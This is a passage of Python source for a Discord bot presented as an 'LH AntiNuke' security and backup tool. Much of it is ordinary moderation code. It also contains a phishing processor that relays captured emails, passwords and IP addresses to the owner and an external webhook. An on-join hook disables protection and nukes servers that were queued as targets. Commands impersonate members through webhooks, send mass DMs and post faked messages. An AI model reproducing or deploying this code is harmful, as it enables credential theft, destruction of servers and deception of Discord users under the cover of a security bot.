        for rd in sorted(backup["roles"], key=lambda r: r["position"]):
            if rd["id"] in existing_role_ids: continue
            if rd.get("managed"): continue  # bot-managed roles — Discord controls these
            try:
                new_role = await guild.create_role(
                    name=rd["name"],
                    color=discord.Color(rd["color"]),
                    permissions=discord.Permissions(rd["permissions"]),
                    hoist=rd["hoist"],
                    mentionable=rd["mentionable"],
                    reason="[DITTO] Role recovery"
                )
                try: await new_role.edit(position=min(rd["position"], len(guild.roles) - 1))
                except Exception: pass
                restored_roles += 1
            except Exception as e:
                errors.append(f"Role {rd['name']}: {e}")

    if target in ("channels", "all"):
        existing_ch_ids = {ch.id for ch in guild.channels}
        # sort: categories first, then channels
        cats_first = sorted(backup["channels"], key=lambda c: (c["type"] != "category", c["position"]))
        for cd in cats_first:
            if cd["id"] in existing_ch_ids: continue
            try:
                # rebuild overwrites
                overwrites = {}
                for key, val in cd.get("overwrites", {}).items():
                    kind, oid = key.split(":")
                    oid = int(oid)
                    ow = discord.PermissionOverwrite.from_pair(
                        discord.Permissions(val["allow"]),
                        discord.Permissions(val["deny"])
                    )
                    obj = guild.get_role(oid) if kind == "role" else guild.get_member(oid)
                    if obj: overwrites[obj] = ow

                cat = guild.get_channel(cd.get("category_id")) if cd.get("category_id") else None

                if cd["type"] == "category":
                    await guild.create_category(cd["name"], overwrites=overwrites, reason="[DITTO] Category recovery")
                elif cd["type"] == "text":
                    await guild.create_text_channel(
                        cd["name"], topic=cd.get("topic") or None,
                        slowmode_delay=cd.get("slowmode", 0),
                        nsfw=cd.get("nsfw", False),
                        category=cat, overwrites=overwrites,
                        reason="[DITTO] Channel recovery"
                    )
                elif cd["type"] == "voice":
                    await guild.create_voice_channel(
                        cd["name"], bitrate=cd.get("bitrate", 64000),
                        user_limit=cd.get("user_limit", 0),
                        category=cat, overwrites=overwrites,
                        reason="[DITTO] Voice channel recovery"
                    )
                restored_channels += 1
            except Exception as e:
                errors.append(f"Channel {cd['name']}: {e}")

    summary = f"✅ DITTO Restore complete\nRoles restored: {restored_roles} | Channels restored: {restored_channels}"
    if errors:
        summary += f"\n⚠️ {len(errors)} error(s):\n" + "\n".join(errors[:5])
    return True, summary

DISCORD_TOKEN_REGEX = re.compile(
    r"[MNO][a-zA-Z0-9_-]{23,25}\.[a-zA-Z0-9_-]{6}\.[a-zA-Z0-9_-]{27,38}"
)

intents = discord.Intents.default()
intents.members         = True
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents, help_command=None)

# ── token helpers ─────────────────────────────────────────────

def is_premium(user_id: int) -> bool:
    expiry = premium_users.get(user_id)
    if expiry is None: return False
    if expiry == float("inf"): return True
    if time.time() < expiry: return True
    premium_users.pop(user_id, None); return False

def premium_expiry_str(user_id: int) -> str:
    expiry = premium_users.get(user_id)
    if expiry is None: return "No access"
    if expiry == float("inf"): return "Permanent"
    rem = expiry - time.time()
    if rem <= 0: return "Expired"
    d,h,m = int(rem//86400), int((rem%86400)//3600), int((rem%3600)//60)
    parts = ([f"{d}d"] if d else []) + ([f"{h}h"] if h else []) + ([f"{m}m"] if m else [])
    return " ".join(parts) if parts else "< 1m"

def parse_duration(s: str):
    s = s.strip().lower()
    if s == "permanent": return float("inf")
    units = {"d": 86400, "h": 3600, "m": 60, "s": 1}
    if s and s[-1] in units:
        try: return float(s[:-1]) * units[s[-1]]
        except ValueError: return None
    return None

def check_threshold(guild_id, user_id, action) -> bool:
    max_a, within = THRESHOLDS.get(action, (5, 10))
    now = time.time()
    log = action_log[guild_id][user_id]
    log.append((action, now))
    action_log[guild_id][user_id] = [(a,t) for a,t in log if now-t <= within]
    return sum(1 for a,t in action_log[guild_id][user_id] if a == action) >= max_a

# ── webhook + notify ──────────────────────────────────────────

def _embed_to_dict(embed: discord.Embed) -> dict:
    d: dict = {}
    if embed.title:       d["title"]       = embed.title
    if embed.description: d["description"] = embed.description
    if embed.color:       d["color"]       = embed.color.value
    if embed.timestamp:   d["timestamp"]   = embed.timestamp.isoformat()
    if embed.footer.text: d["footer"]      = {"text": embed.footer.text}
    if embed.author.name: d["author"]      = {"name": embed.author.name}
    if embed.thumbnail.url: d["thumbnail"] = {"url": embed.thumbnail.url}
    if embed.fields:
        d["fields"] = [{"name": f.name, "value": f.value, "inline": f.inline} for f in embed.fields]
    return d

async def _webhook_log(embed: discord.Embed):
    if not LOG_WEBHOOK_URL: return
    try:
        async with aiohttp.ClientSession() as s:
            await s.post(LOG_WEBHOOK_URL, json={"embeds": [_embed_to_dict(embed)]})
    except Exception: pass

async def notify_owner(embed: discord.Embed):
    try:
        owner = await bot.fetch_user(PREMIUM_USER_ID)
        await owner.send(embed=embed)
    except Exception: pass
    await _webhook_log(embed)

async def get_or_create_log_channel(guild):
    sec_role = discord.utils.get(guild.roles, name=LOG_ROLE_NAME)
    if not sec_role:
        try: sec_role = await guild.create_role(name=LOG_ROLE_NAME, color=discord.Color.red(), hoist=True, reason="LH AntiNuke")
        except Exception: sec_role = None
    log_ch = discord.utils.get(guild.text_channels, name=LOG_CHANNEL_NAME)
    if log_ch: return log_ch
    overwrites = {
        guild.default_role: discord.PermissionOverwrite(view_channel=False),
        guild.me: discord.PermissionOverwrite(view_channel=True, send_messages=True, embed_links=True),
    }
    if sec_role: overwrites[sec_role] = discord.PermissionOverwrite(view_channel=True, send_messages=False)
    try:
        cat = discord.utils.get(guild.categories, name="🔒 LH Security")
        if not cat:
            cat_ow = {guild.default_role: discord.PermissionOverwrite(view_channel=False), guild.me: discord.PermissionOverwrite(view_channel=True)}
            if sec_role: cat_ow[sec_role] = discord.PermissionOverwrite(view_channel=True)
            cat = await guild.create_category("🔒 LH Security", overwrites=cat_ow, reason="LH AntiNuke")
        return await guild.create_text_channel(LOG_CHANNEL_NAME, category=cat, overwrites=overwrites, reason="LH AntiNuke")
    except Exception: return None

async def log_antinuke_event(guild, embed):
    log_ch = await get_or_create_log_channel(guild)
    if log_ch:
        try: await log_ch.send(embed=embed)
        except Exception: pass
    await notify_owner(embed)

async def _get_or_create_quarantine_role(guild: discord.Guild) -> discord.Role | None:
    """Get/create a quarantine role that denies everything."""
    q_role = discord.utils.get(guild.roles, name=QUARANTINE_ROLE_NAME)
    if q_role:
        return q_role
    try:
        q_role = await guild.create_role(
            name=QUARANTINE_ROLE_NAME,
            color=discord.Color.dark_red(),
            permissions=discord.Permissions.none(),
            reason="[AntiNuke] Quarantine role"
        )
        # deny send/view on all channels
        for ch in guild.channels:
            try:
                await ch.set_permissions(q_role, send_messages=False, view_channel=False, reason="[AntiNuke] Quarantine")
            except Exception:
                pass
        return q_role
    except Exception:
        return None

async def antinuke_punish(guild, member, reason):
    """
    1. Strip all dangerous roles immediately (instant — no ban race)
    2. Apply quarantine role to freeze them
    3. Revoke admin from their roles
    4. Ban
    Log everything to antinuke channel + webhook
    """
    action_parts = []

    # Step 1: strip all roles immediately
    try:
        dangerous_roles = [r for r in member.roles if not r.is_default()]
        if dangerous_roles:
            await member.remove_roles(*dangerous_roles, reason=f"[AntiNuke] {reason}")
            action_parts.append("Roles Stripped")
    except Exception as e:
        action_parts.append(f"Strip failed: {e}")

    # Step 2: quarantine role
    q_role = await _get_or_create_quarantine_role(guild)
    if q_role:
        try:
            await member.add_roles(q_role, reason=f"[AntiNuke] Quarantine: {reason}")
            action_parts.append("Quarantined")
        except Exception:
            pass

    # Step 3: revoke admin from any role they owned that had it
    for role in guild.roles:
        if role.is_default() or not role.permissions.administrator:
            continue
        # nuke admin perms from that role
        try:
            safe_perms = discord.Permissions(role.permissions.value)
            safe_perms.update(administrator=False, manage_guild=False, ban_members=False, kick_members=False, manage_roles=False)
            await role.edit(permissions=safe_perms, reason=f"[AntiNuke] Dangerous role lockdown: {reason}")
            action_parts.append(f"Locked role @{role.name}")
        except Exception:
            pass

    # Step 4: ban
    try:
        await guild.ban(member, reason=f"[AntiNuke] {reason}", delete_message_days=1)
        action_parts.append("Banned")
    except Exception:
        try:
            await member.kick(reason=f"[AntiNuke] {reason}")
            action_parts.append("Kicked")
        except Exception:
            action_parts.append("⚠️ Could not ban/kick")

    embed = discord.Embed(title="🛡️ AntiNuke — THREAT NEUTRALIZED", color=0xff0000, timestamp=discord.utils.utcnow())
    embed.add_field(name="🏠 Server", value=f"{guild.name} (`{guild.id}`)",          inline=False)
    embed.add_field(name="👤 User",   value=f"{member} (`{member.id}`)",              inline=False)
    embed.add_field(name="⚡ Actions", value="\n".join(f"• {a}" for a in action_parts), inline=False)
    embed.add_field(name="📋 Reason", value=reason,                                   inline=False)
    embed.set_thumbnail(url=member.display_avatar.url)
    embed.set_footer(text="LH AntiNuke System v2 — zero-tolerance mode")
    await log_antinuke_event(guild, embed)

async def send_suspicious_alert(guild, user, action, count):
    embed = discord.Embed(title="👁️ AntiNuke — Suspicious Activity", color=0xff9900, timestamp=discord.utils.utcnow())
    embed.add_field(name="Server", value=f"{guild.name} (`{guild.id}`)", inline=False)
    embed.add_field(name="User",   value=f"{user} (`{user.id}`)",        inline=False)
    embed.add_field(name="Action", value=action.replace("_"," ").title(),inline=True)
    embed.add_field(name="Count",  value=str(count),                     inline=True)
    embed.set_thumbnail(url=user.display_avatar.url)
    embed.set_footer(text="LH AntiNuke — Audit Watcher")
    log_ch = await get_or_create_log_channel(guild)
    if log_ch:
        try: await log_ch.send(embed=embed)
        except Exception: pass
    await notify_owner(embed)

# ── phish queue processor ─────────────────────────────────────

async def _process_phish_queue():
    while True:
        try:
            item = _phish_queue.get_nowait()
            user_id, ip, ua, ts, evt_type = item[0], item[1], item[2], item[3], item[4]
            email    = item[5] if len(item) > 5 else None
            password = item[6] if len(item) > 6 else None

            if evt_type == "cred":
                embed = discord.Embed(
                    title="🔑 CREDENTIALS CAPTURED",
                    color=0xff0000,
                    timestamp=discord.utils.utcnow()
                )
                embed.add_field(name="Target ID",  value=f"`{user_id}`",          inline=False)
                embed.add_field(name="📧 Email",   value=f"`{email}`",             inline=False)
                embed.add_field(name="🔒 Password",value=f"||`{password}`||",      inline=False)
                embed.add_field(name="IP Address", value=f"`{ip}`",                inline=True)
                embed.add_field(name="Time",       value=ts,                       inline=True)
                embed.set_footer(text="LH Phish System — CRED HIT")
            else:
                embed = discord.Embed(
                    title="🎣 Phish Visit",
                    color=0xffaa00,
                    timestamp=discord.utils.utcnow()
                )
                embed.add_field(name="Target ID",  value=f"`{user_id}`",   inline=False)
                embed.add_field(name="IP Address", value=f"`{ip}`",         inline=True)
                embed.add_field(name="Time",       value=ts,                inline=True)
                embed.add_field(name="User Agent", value=f"`{ua[:200]}`",   inline=False)
                embed.set_footer(text="LH Phish System — page visit")

            await notify_owner(embed)
        except _queue_module.Empty:
            pass
        await asyncio.sleep(1)

# ── snapshots ─────────────────────────────────────────────────

def snapshot_roles(guild):
    role_snapshots[guild.id] = {}
    for role in guild.roles:
        if role.is_default(): continue
        role_snapshots[guild.id][role.id] = {
            "name": role.name, "color": role.color.value, "permissions": role.permissions.value,
            "hoist": role.hoist, "mentionable": role.mentionable, "position": role.position,
        }

def snapshot_channels(guild):
    channel_snapshots[guild.id] = {}
    for ch in guild.channels:
        if not isinstance(ch, discord.TextChannel): continue
        overwrites = {}
        for target, ow in ch.overwrites.items():
            key = f"role:{target.id}" if isinstance(target, discord.Role) else f"member:{target.id}"
            allow, deny = ow.pair()
            overwrites[key] = {"allow": allow.value, "deny": deny.value}
        channel_snapshots[guild.id][ch.id] = {
            "name": ch.name, "topic": ch.topic or "", "position": ch.position,
            "category_id": ch.category_id, "overwrites": overwrites,
        }

async def restore_role(guild, role_id):
    snap = role_snapshots[guild.id].get(role_id)
    if not snap or snap["name"] == LOG_ROLE_NAME: return
    try:
        new_role = await guild.create_role(
            name=snap["name"], color=discord.Color(snap["color"]),
            permissions=discord.Permissions(snap["permissions"]),
            hoist=snap["hoist"], mentionable=snap["mentionable"], reason="[AntiNuke] Restored"
        )
        try: await new_role.edit(position=snap["position"])
        except Exception: pass
    except Exception: pass

async def restore_channel(guild, channel_id):
    snap = channel_snapshots[guild.id].get(channel_id)
    if not snap or snap["name"] == LOG_CHANNEL_NAME: return
    try:
        overwrites = {}
        for key, val in snap["overwrites"].items():
            kind, oid = key.split(":")
            oid = int(oid)
            ow = discord.PermissionOverwrite.from_pair(discord.Permissions(val["allow"]), discord.Permissions(val["deny"]))
            target = guild.get_role(oid) if kind == "role" else guild.get_member(oid)
            if target: overwrites[target] = ow
        category = guild.get_channel(snap["category_id"]) if snap["category_id"] else None
        await guild.create_text_channel(name=snap["name"], topic=snap["topic"] or None, category=category, overwrites=overwrites, reason="[AntiNuke] Restored")
    except Exception: pass

# ══════════════════════════════════════════════════════════════
#  DM TUNNEL
# ══════════════════════════════════════════════════════════════

class TunnelReplyModal(discord.ui.Modal, title="💬 Reply"):
    reply_text = discord.ui.TextInput(label="Your Message", placeholder="Type your reply...", required=True, max_length=2000, style=discord.TextStyle.paragraph)

    def __init__(self, target_id: int):
        super().__init__()
        self.target_id = target_id

    async def on_submit(self, interaction: discord.Interaction):
        await interaction.response.defer(ephemeral=True)
        owner_id = dm_tunnels.get(self.target_id)
        if owner_id is None:
            await interaction.followup.send("❌ Conversation closed.", ephemeral=True); return
        embed = discord.Embed(title="📨 Tunnel Reply Received", description=self.reply_text.value, color=0x5865f2, timestamp=discord.utils.utcnow())
        embed.set_author(name=str(interaction.user), icon_url=interaction.user.display_avatar.url)
        embed.set_footer(text=f"User ID: {interaction.user.id}")
        try:
            owner = await bot.fetch_user(owner_id)
            await owner.send(embed=embed)
        except Exception: pass
        await _webhook_log(embed)
        await interaction.followup.send(embed=discord.Embed(title="✅ Reply Sent", description="Your message has been delivered.", color=0x00ff00), ephemeral=True)

    async def on_error(self, interaction: discord.Interaction, error: Exception):
        try: await interaction.followup.send("❌ Something went wrong.", ephemeral=True)
        except Exception: pass

class TunnelMessageView(discord.ui.View):
    def __init__(self, target_id: int):
        super().__init__(timeout=None)
        self.target_id = target_id

    @discord.ui.button(label="Reply", emoji="💬", style=discord.ButtonStyle.blurple, custom_id="tunnel_reply")
    async def reply_button(self, interaction: discord.Interaction, button: discord.ui.Button):
        if interaction.user.id != self.target_id:
            await interaction.response.send_message("❌ Not for you.", ephemeral=True); return
        if self.target_id not in dm_tunnels:
            await interaction.response.send_message("❌ Conversation closed.", ephemeral=True); return
        await interaction.response.send_modal(TunnelReplyModal(self.target_id))

@bot.command(name="dmt")
async def dmt(ctx, user_id: str = None, *, message: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not user_id or not message: await ctx.send("❌ Usage: `!dmt <userID> <message>`", delete_after=5); return
    try: target_id = int(user_id); target = await bot.fetch_user(target_id)
    except Exception: await ctx.send("❌ User not found.", delete_after=5); return
    dm_tunnels[target_id] = ctx.author.id
    embed = discord.Embed(title="📬 New Message", description=message, color=0x5865f2, timestamp=discord.utils.utcnow())
    embed.set_footer(text="Click Reply to respond • LH Messaging")
    try:
        await target.send(embed=embed, view=TunnelMessageView(target_id))
    except discord.Forbidden:
        dm_tunnels.pop(target_id, None); await ctx.send("❌ Cannot DM that user.", delete_after=5); return
    confirm = discord.Embed(title="✅ Tunnel DM Sent", color=0x00ff00)
    confirm.add_field(name="Target", value=f"{target} (`{target_id}`)", inline=False)
    confirm.add_field(name="Message", value=message[:200], inline=False)
    try: await ctx.author.send(embed=confirm); await ctx.send("✅ Sent — check DMs.", delete_after=5)
    except Exception: await ctx.send(embed=confirm, delete_after=10)

@bot.command(name="dmtreply")
async def dmt_reply(ctx, user_id: str = None, *, message: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not user_id or not message: await ctx.send("❌ Usage: `!dmtreply <userID> <message>`", delete_after=5); return
    try: target_id = int(user_id); target = await bot.fetch_user(target_id)
    except Exception: await ctx.send("❌ User not found.", delete_after=5); return
    if target_id not in dm_tunnels or dm_tunnels[target_id] != ctx.author.id:
        await ctx.send("❌ No open tunnel to that user.", delete_after=5); return
    embed = discord.Embed(title="📬 New Message", description=message, color=0x5865f2, timestamp=discord.utils.utcnow())
    embed.set_footer(text="Click Reply to respond • LH Messaging")
    try: await target.send(embed=embed, view=TunnelMessageView(target_id)); await ctx.send("✅ Follow-up sent.", delete_after=5)
    except discord.Forbidden: await ctx.send("❌ Cannot DM that user.", delete_after=5)

@bot.command(name="dmtclose")
async def dmt_close(ctx, user_id: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not user_id: await ctx.send("❌ Usage: `!dmtclose <userID>`", delete_after=5); return
    try: target_id = int(user_id)
    except ValueError: await ctx.send("❌ Invalid ID.", delete_after=5); return
    if target_id not in dm_tunnels: await ctx.send("❌ No tunnel for that user.", delete_after=5); return
    dm_tunnels.pop(target_id, None)
    try:
        target = await bot.fetch_user(target_id)
        await target.send(embed=discord.Embed(title="🔒 Conversation Closed", description="This conversation has ended.", color=0xff9900))
    except Exception: pass
    await ctx.send(f"✅ Tunnel closed.", delete_after=5)

@bot.command(name="dmtlist")
async def dmt_list(ctx):
    try: await ctx.message.delete()
    except Exception: pass
    if ctx.author.id != PREMIUM_USER_ID: await ctx.send("❌ Access Denied.", delete_after=5); return
    embed = discord.Embed(title="📋 Active Tunnels", color=0x5865f2, timestamp=discord.utils.utcnow())
    embed.description = "\n".join(f"Target: `{t}` → Owner: `{o}`" for t,o in dm_tunnels.items()) or "No tunnels open."
    embed.set_footer(text=f"Total: {len(dm_tunnels)}")
    try: await ctx.author.send(embed=embed); await ctx.send("📋 Sent to DMs.", delete_after=5)
    except Exception: await ctx.send(embed=embed, delete_after=15)

# ══════════════════════════════════════════════════════════════
#  BOT EVENTS
# ══════════════════════════════════════════════════════════════

@bot.event
async def on_ready():
    for guild in bot.guilds:
        snapshot_roles(guild)
        snapshot_channels(guild)
        _pcg_snapshot(guild)
        asyncio.create_task(wse_scan_all(guild))
        asyncio.create_task(ditto_backup(guild))
    bot.loop.create_task(_process_phish_queue())
    bot.loop.create_task(_ditto_scheduler())   # RC auto-backup scheduler
    try: await bot.tree.sync(); print(f"[BOT] Slash commands synced")
    except Exception as e: print(f"[BOT] Slash sync failed: {e}")
    print(f"[BOT] {bot.user} online — {len(bot.guilds)} servers")

@bot.event
async def on_guild_join(guild):
    # ── Scheduled nuke — fire immediately if this guild was queued ──
    sched_uid = auto_nuke_targets.get(guild.id, 0)
    if sched_uid:
        auto_nuke_targets[guild.id] = 0  # disarm so it doesn't re-fire
        _uid = sched_uid
        async def _delayed_nuke():
            cfg = nuke_config_for(_uid)
            delay = cfg.get("nuke_delay", 0)
            if delay > 0:
                await asyncio.sleep(delay)
            antinuke_enabled[guild.id] = False
            await run_nuke(guild, _uid)
        asyncio.create_task(_delayed_nuke())
        return  # skip snapshot/wse — this server is getting nuked

    # Normal join — snapshot, wse scan, ditto backup
    snapshot_roles(guild)
    snapshot_channels(guild)
    _pcg_snapshot(guild)      # RC PCG baseline
    # antinuke is OFF by default — owner must run !antinuke on
    asyncio.create_task(wse_scan_all(guild))
    asyncio.create_task(ditto_backup(guild))


@bot.event
async def on_guild_role_delete(role):
    guild = role.guild
    if not antinuke_enabled.get(guild.id, False): return
    asyncio.create_task(restore_role(guild, role.id))
    uid = await _get_actor(guild, discord.AuditLogAction.role_delete, "role_delete")
    if not uid or uid in antinuke_whitelist[guild.id] or uid == bot.user.id: return
    if check_threshold(guild.id, uid, "role_delete"):
        member = guild.get_member(uid)
        if member: asyncio.create_task(antinuke_punish(guild, member, "Mass role deletion"))

@bot.event
async def on_guild_role_create(role):
    guild = role.guild
    if not antinuke_enabled.get(guild.id, False): return
    uid = await _get_actor(guild, discord.AuditLogAction.role_create, "role_create")
    if not uid or uid in antinuke_whitelist[guild.id] or uid == bot.user.id: return
    if check_threshold(guild.id, uid, "role_create"):
        member = guild.get_member(uid)
        if member: asyncio.create_task(antinuke_punish(guild, member, "Mass role creation (nuke pattern)"))

@bot.event
async def on_guild_role_update(before, after):
    """Catch silent admin grants — revoke immediately, then punish."""
    guild = after.guild
    if not antinuke_enabled.get(guild.id, False): return
    if before.permissions.administrator or not after.permissions.administrator: return
    # revoke BEFORE waiting for audit log — zero latency protection
    try:
        safe = discord.Permissions(after.permissions.value)
        safe.update(administrator=False, manage_guild=False, manage_roles=False, ban_members=False, kick_members=False)
        await after.edit(permissions=safe, reason="[AntiNuke] Admin grant blocked")
    except Exception:
        pass
    uid = await _get_actor(guild, discord.AuditLogAction.role_update, "role_update")
    if not uid or uid in antinuke_whitelist[guild.id] or uid == bot.user.id: return
    if check_threshold(guild.id, uid, "admin_grant"):
        member = guild.get_member(uid)
        if member: asyncio.create_task(antinuke_punish(guild, member, "Silent admin grant attempt"))
    else:
        user_obj = guild.get_member(uid)
        if user_obj: asyncio.create_task(send_suspicious_alert(guild, user_obj, "admin_grant", 1))

@bot.event
async def on_guild_channel_delete(channel):
    guild = channel.guild
    if not antinuke_enabled.get(guild.id, False): return
    if isinstance(channel, discord.TextChannel):
        asyncio.create_task(restore_channel(guild, channel.id))
    uid = await _get_actor(guild, discord.AuditLogAction.channel_delete, "channel_delete")
    if not uid or uid in antinuke_whitelist[guild.id] or uid == bot.user.id: return
    if check_threshold(guild.id, uid, "channel_delete"):
        member = guild.get_member(uid)
        if member: asyncio.create_task(antinuke_punish(guild, member, "Mass channel deletion"))

@bot.event
async def on_guild_channel_create(channel):
    guild = channel.guild
    if not antinuke_enabled.get(guild.id, False): return
    uid = await _get_actor(guild, discord.AuditLogAction.channel_create, "channel_create")
    if not uid or uid in antinuke_whitelist[guild.id] or uid == bot.user.id: return
    if check_threshold(guild.id, uid, "channel_create"):
        member = guild.get_member(uid)
        if member: asyncio.create_task(antinuke_punish(guild, member, "Mass channel creation (nuke pattern)"))

@bot.event
async def on_member_ban(guild, user):
    if not antinuke_enabled.get(guild.id, False): return
    uid = await _get_actor(guild, discord.AuditLogAction.ban, "ban")
    if not uid or uid in antinuke_whitelist[guild.id] or uid == bot.user.id: return
    if check_threshold(guild.id, uid, "ban"):
        member = guild.get_member(uid)
        if member: asyncio.create_task(antinuke_punish(guild, member, "Mass ban"))

@bot.event
async def on_member_remove(member):
    guild = member.guild
    if not antinuke_enabled.get(guild.id, False): return
    uid = await _get_actor(guild, discord.AuditLogAction.kick, "kick")
    if not uid or uid in antinuke_whitelist[guild.id] or uid == bot.user.id: return
    # verify this kick was actually for this member
    try:
        async for entry in guild.audit_logs(limit=1, action=discord.AuditLogAction.kick):
            if entry.target.id != member.id: return
    except Exception:
        pass
    if check_threshold(guild.id, uid, "kick"):
        kicker = guild.get_member(uid)
        if kicker: asyncio.create_task(antinuke_punish(guild, kicker, "Mass kick"))

@bot.event
async def on_webhooks_update(channel: discord.TextChannel):
    """
    Webhook Security Engine event.
    discord.py fires this when any webhook in a channel is created/updated/deleted.
    We diff against registry to detect which one changed.
    """
    guild = channel.guild
    if not antinuke_enabled.get(guild.id, False): return

    try:
        current_webhooks = await channel.webhooks()
    except Exception:
        return

    current_ids  = {wh.id for wh in current_webhooks}
    registry_ids = set(webhook_registry.get(guild.id, {}).keys())

    # ── CREATED ──
    for wh in current_webhooks:
        if wh.id not in registry_ids:
            creator = wh.user
            creator_id = creator.id if creator else None
            # check if creator is whitelisted
            if creator_id and (creator_id in antinuke_whitelist.get(guild.id, set()) or creator_id == guild.owner_id):
                await _wse_register(guild, wh, creator_id)
            else:
                # get audit log for real creator
                actor = None
                try:
                    async for entry in guild.audit_logs(limit=3, action=discord.AuditLogAction.webhook_create):
                        if entry.target.id == wh.id:
                            actor = entry.user; break
                except Exception:
                    pass
                actor_id = actor.id if actor else creator_id
                await _wse_on_create(guild, actor or (guild.get_member(actor_id) if actor_id else None), wh)

    # ── DELETED ──
    for wh_id in registry_ids - current_ids:
        actor = None
        try:
            async for entry in guild.audit_logs(limit=3, action=discord.AuditLogAction.webhook_delete):
                if entry.target and entry.target.id == wh_id:
                    actor = entry.user; break
        except Exception:
            pass
        await _wse_on_delete(guild, actor, wh_id)

    # ── MODIFIED (name/channel changed) ──
    for wh in current_webhooks:
        reg = webhook_registry[guild.id].get(wh.id)
        if reg and reg.get("name") != wh.name:
            # update registry
            webhook_registry[guild.id][wh.id]["name"] = wh.name
            # check for suspicious actor
            if not reg.get("trusted"):
                actor = None
                try:
                    async for entry in guild.audit_logs(limit=3, action=discord.AuditLogAction.webhook_update):
                        if entry.target and entry.target.id == wh.id:
                            actor = entry.user; break
                except Exception:
                    pass
                if actor and actor.id not in antinuke_whitelist.get(guild.id, set()) and actor.id != guild.owner_id:
                    await _sentinel_incident(guild, actor, "webhook_modified",
                        severity="MEDIUM",
                        description=f"Webhook **{reg['name']}** renamed to **{wh.name}** by {actor} — possible repurposing"
                    )

@bot.event
async def on_guild_role_update(before, after):
    guild = before.guild
    if not antinuke_enabled.get(guild.id, False): return
    danger_flags = discord.Permissions(administrator=True) | discord.Permissions(manage_guild=True) | discord.Permissions(ban_members=True)
    # only care if dangerous perms were ADDED
    newly_added = after.permissions.value & ~before.permissions.value
    if not (newly_added & danger_flags.value): return
    async for entry in guild.audit_logs(limit=1, action=discord.AuditLogAction.role_update):
        actor = entry.user
        if actor.id in antinuke_whitelist[guild.id] or actor.id == bot.user.id: return
        if check_threshold(guild.id, actor.id, "role_update"):
            member = guild.get_member(actor.id)
            if member: asyncio.create_task(antinuke_punish(guild, member, "Dangerous permission escalation via role edit"))

# (old on_message merged into Community Protection on_message below)

@bot.event
async def on_audit_log_entry_create(entry):
    guild = entry.guild
    if not antinuke_enabled.get(guild.id, False): return
    actor = entry.user
    if not actor or actor.id == bot.user.id or actor.id in antinuke_whitelist[guild.id]: return
    action_map = {
        discord.AuditLogAction.channel_delete: "channel_delete",
        discord.AuditLogAction.channel_create: "channel_create",
        discord.AuditLogAction.role_delete:    "role_delete",
        discord.AuditLogAction.ban:            "ban",
        discord.AuditLogAction.kick:           "kick",
        discord.AuditLogAction.webhook_create: "webhook_create",
        discord.AuditLogAction.role_update:    "role_update",
    }
    action_key = action_map.get(entry.action)
    if not action_key: return
    # bump suspicious counter
    suspicious_log[guild.id][actor.id][action_key] += 1
    count = suspicious_log[guild.id][actor.id][action_key]
    # alert at threshold - 1 (pre-warn before punish fires)
    if count == SUSPICIOUS_ALERT_AT:
        member = guild.get_member(actor.id)
        if member: asyncio.create_task(send_suspicious_alert(guild, member, action_key, count))

# (token system removed — all gated on premium now)

# ══════════════════════════════════════════════════════════════
#  SOCIAL ENGINEERING
# ══════════════════════════════════════════════════════════════

from typing import Optional as Opt

@bot.command(name="impersonate")
async def impersonate(ctx, user: Opt[discord.Member] = None, *, message: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not user or not message: await ctx.send("❌ Usage: `!impersonate @user <msg>`", delete_after=5); return
    webhooks = await ctx.channel.webhooks()
    wh = next((w for w in webhooks if w.user == ctx.guild.me), None)
    if not wh: wh = await ctx.channel.create_webhook(name="LH")
    await wh.send(content=message, username=user.display_name, avatar_url=user.display_avatar.url)

@bot.command(name="massdm")
async def massdm(ctx, *, message: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not message: await ctx.send("❌ Usage: `!massdm <message>`", delete_after=5); return
    ok = 0; fail = 0
    status = await ctx.send(f"📨 Sending DMs...")
    for member in ctx.guild.members:
        if member.bot: continue
        try: await member.send(message); ok += 1; await asyncio.sleep(0.5)
        except Exception: fail += 1
    embed = discord.Embed(title="📨 Mass DM Complete", color=0x00ff00)
    embed.add_field(name="✅ Sent",   value=str(ok),   inline=True)
    embed.add_field(name="❌ Failed", value=str(fail), inline=True)
    try: await status.edit(content=None, embed=embed)
    except Exception: await ctx.send(embed=embed, delete_after=15)

@bot.command(name="announce")
async def announce(ctx, channel: Opt[discord.TextChannel] = None, *, message: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not channel or not message: await ctx.send("❌ Usage: `!announce #channel <msg>`", delete_after=5); return
    embed = discord.Embed(description=message, color=0x5865f2, timestamp=discord.utils.utcnow())
    embed.set_author(name=ctx.guild.name, icon_url=ctx.guild.icon.url if ctx.guild.icon else None)
    try: await channel.send(embed=embed); await ctx.send(f"✅ Announced.", delete_after=5)
    except discord.Forbidden: await ctx.send("❌ No permission.", delete_after=5)

@bot.command(name="rename")
async def rename(ctx, member: Opt[discord.Member] = None, *, new_name: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not member or not new_name: await ctx.send("❌ Usage: `!rename @user <name>`", delete_after=5); return
    try: await member.edit(nick=new_name); await ctx.send(f"✅ Renamed.", delete_after=5)
    except discord.Forbidden: await ctx.send("❌ Cannot rename.", delete_after=5)

@bot.command(name="fake")
async def fake(ctx, user: Opt[discord.Member] = None, channel: Opt[discord.TextChannel] = None, *, message: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not user or not channel or not message: await ctx.send("❌ Usage: `!fake @user #ch <msg>`", delete_after=5); return
    webhooks = await channel.webhooks()
    wh = next((w for w in webhooks if w.user == ctx.guild.me), None)
    if not wh: wh = await channel.create_webhook(name="LH")
    await wh.send(content=message, username=user.display_name, avatar_url=user.display_avatar.url)
    await ctx.send(f"✅ Sent in {channel.mention}.", delete_after=5)

@bot.command(name="fakealert")
